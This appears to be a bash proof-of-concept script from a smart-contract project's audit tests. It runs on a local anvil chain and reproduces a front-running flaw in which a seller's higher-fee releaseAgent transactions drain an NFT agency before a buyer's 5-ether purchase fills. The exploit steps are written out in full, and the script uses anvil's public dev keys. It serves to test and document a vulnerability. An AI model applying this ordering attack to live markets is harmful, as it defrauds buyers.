#!/usr/bin/env bash
# Hostile audit A1 on a real node: the agency parent is sold empty because the seller's releaseAgent
# transactions are ordered ahead of the buyer's fill in the same block.
#
# Local anvil only, with anvil's published dev keys. Never point this at a live RPC.
#
#   cd deploy/iNFT4 && forge build && bash test/hostile/anvil/a1_parent_drain.sh
#
# Exit 0 = the drain reproduced (buyer owns the parent, seller owns every agent, seller was paid).
set -euo pipefail
cd "$(dirname "$0")/../../.."   # deploy/iNFT4

PORT="${PORT:-28545}"
RPC="http://127.0.0.1:$PORT"
# anvil dev accounts 0..3 (public test keys; local chain 31337 only)
ADMIN_PK=0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80
ALICE_PK=0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d
BOB_PK=0x5de4111afa1a4b94908f83103eb1f1706367c2e68ca870fc3fb9a804cdab365a
ADMIN=$(cast wallet address $ADMIN_PK)
ALICE=$(cast wallet address $ALICE_PK)
BOB=$(cast wallet address $BOB_PK)
ORACLE=$(cast wallet address 0x7c852118294e51e653712a81e05800f419141751be58f605c371e15141b007a6)
ZERO=0x0000000000000000000000000000000000000000

anvil --port "$PORT" --silent --order fees &
ANVIL=$!
trap 'kill $ANVIL 2>/dev/null || true' EXIT
for _ in $(seq 50); do cast chain-id --rpc-url "$RPC" >/dev/null 2>&1 && break; sleep 0.2; done

# --constructor-args is variadic, so it must come last
create() { forge create --rpc-url "$RPC" --broadcast --json "$@" | jq -r .deployedTo; }

NFT=$(create src/iNFT_7857.sol:iNFT_7857 --private-key $ADMIN_PK \
  --constructor-args "mindX iNFT-7857" MINFT $ADMIN $ADMIN 500 $ORACLE $ADMIN 0)
AGENCY=$(create src/Agency.sol:Agency --private-key $ADMIN_PK --constructor-args $NFT $ADMIN $ADMIN)
MARKET=$(create test/hostile/A_Base.t.sol:NaiveMarket --private-key $ADMIN_PK)
MINTER=$(cast call $NFT "MINTER_ROLE()(bytes32)" --rpc-url "$RPC")
cast send $NFT "grantRole(bytes32,address)" $MINTER $AGENCY --private-key $ADMIN_PK --rpc-url "$RPC" >/dev/null
echo "iNFT $NFT  Agency $AGENCY  Market $MARKET"

# Alice creates an agency of three open agents and lists the parent for 5 ether.
SPEC() { echo "($1,ar://agency,0x0000000000000000000000000000000000000000000000000000000000000000,768,1,t,false,0x0000000000000000000000000000000000000000000000000000000000000000,0x,false)"; }
R1=0x$(printf '%064x' 0xa101); R2=0x$(printf '%064x' 0xa102); R3=0x$(printf '%064x' 0xa103)
cast send $AGENCY \
  "createAgency((address,address,address,string),(bytes32,string,bytes32,uint256,uint8,string,bool,bytes32,bytes,bool)[])" \
  "($ZERO,$ZERO,$ZERO,alice-agency)" "[$(SPEC $R1),$(SPEC $R2),$(SPEC $R3)]" \
  --value 0.1ether --private-key $ALICE_PK --rpc-url "$RPC" >/dev/null
AID=1
cast send $AGENCY "approve(address,uint256)" $MARKET $AID --private-key $ALICE_PK --rpc-url "$RPC" >/dev/null
cast send $MARKET "list(address,uint256,uint256)" $AGENCY $AID 5ether --private-key $ALICE_PK --rpc-url "$RPC" >/dev/null
echo "before: agentsOf(1) = $(cast call $AGENCY 'agentsOf(uint256)(uint256[])' $AID --rpc-url "$RPC")"
for i in 1 2 3; do echo "  agent $i owner $(cast call $NFT 'ownerOf(uint256)(address)' $i --rpc-url "$RPC")"; done

# Mempool phase: stop mining. Bob submits his fill FIRST, with a 1 gwei tip.
cast rpc evm_setAutomine false --rpc-url "$RPC" >/dev/null
ALICE_BAL0=$(cast balance $ALICE --rpc-url "$RPC")
cast send $MARKET "buy(address,uint256)" $AGENCY $AID --value 5ether --legacy --gas-price 2gwei \
  --gas-limit 300000 --private-key $BOB_PK --rpc-url "$RPC" --async >/dev/null
# Alice sees it and back-fills three releases with a 50 gwei tip; --order fees mines hers first.
N0=$(cast nonce $ALICE --rpc-url "$RPC")   # explicit nonces: cast reads "latest", not "pending"
for i in 1 2 3; do
  cast send $AGENCY "releaseAgent(uint256,uint256)" $AID $i --nonce $((N0 + i - 1)) --legacy --gas-price 90gwei \
    --gas-limit 200000 --private-key $ALICE_PK --rpc-url "$RPC" --async >/dev/null
done
cast rpc evm_mine --rpc-url "$RPC" >/dev/null
cast rpc evm_setAutomine true --rpc-url "$RPC" >/dev/null

echo "block txs (in order):"
cast block latest --json --rpc-url "$RPC" | jq -r '.transactions[]' | while read -r h; do
  printf '  %s from %s status %s\n' "$h" "$(cast tx $h from --rpc-url "$RPC")" "$(cast receipt $h status --rpc-url "$RPC")"
done

PARENT_OWNER=$(cast call $AGENCY "ownerOf(uint256)(address)" $AID --rpc-url "$RPC")
echo "after: parent owner $PARENT_OWNER (bob $BOB)"
FAIL=0
[ "$(echo $PARENT_OWNER | tr A-F a-f)" = "$(echo $BOB | tr A-F a-f)" ] || FAIL=1
for i in 1 2 3; do
  O=$(cast call $NFT 'ownerOf(uint256)(address)' $i --rpc-url "$RPC")
  echo "  agent $i owner $O (alice $ALICE)"
  [ "$(echo $O | tr A-F a-f)" = "$(echo $ALICE | tr A-F a-f)" ] || FAIL=1
done
echo "  agentsOf(1) still = $(cast call $AGENCY 'agentsOf(uint256)(uint256[])' $AID --rpc-url "$RPC")"
ALICE_BAL1=$(cast balance $ALICE --rpc-url "$RPC")
echo "  alice balance delta (wei, net of her gas) = $(python3 -c "print($ALICE_BAL1-$ALICE_BAL0)")"
if [ $FAIL -eq 0 ]; then echo "A1 REPRODUCED: bob paid 5 ether for an empty agency"; else echo "A1 not reproduced"; exit 1; fi
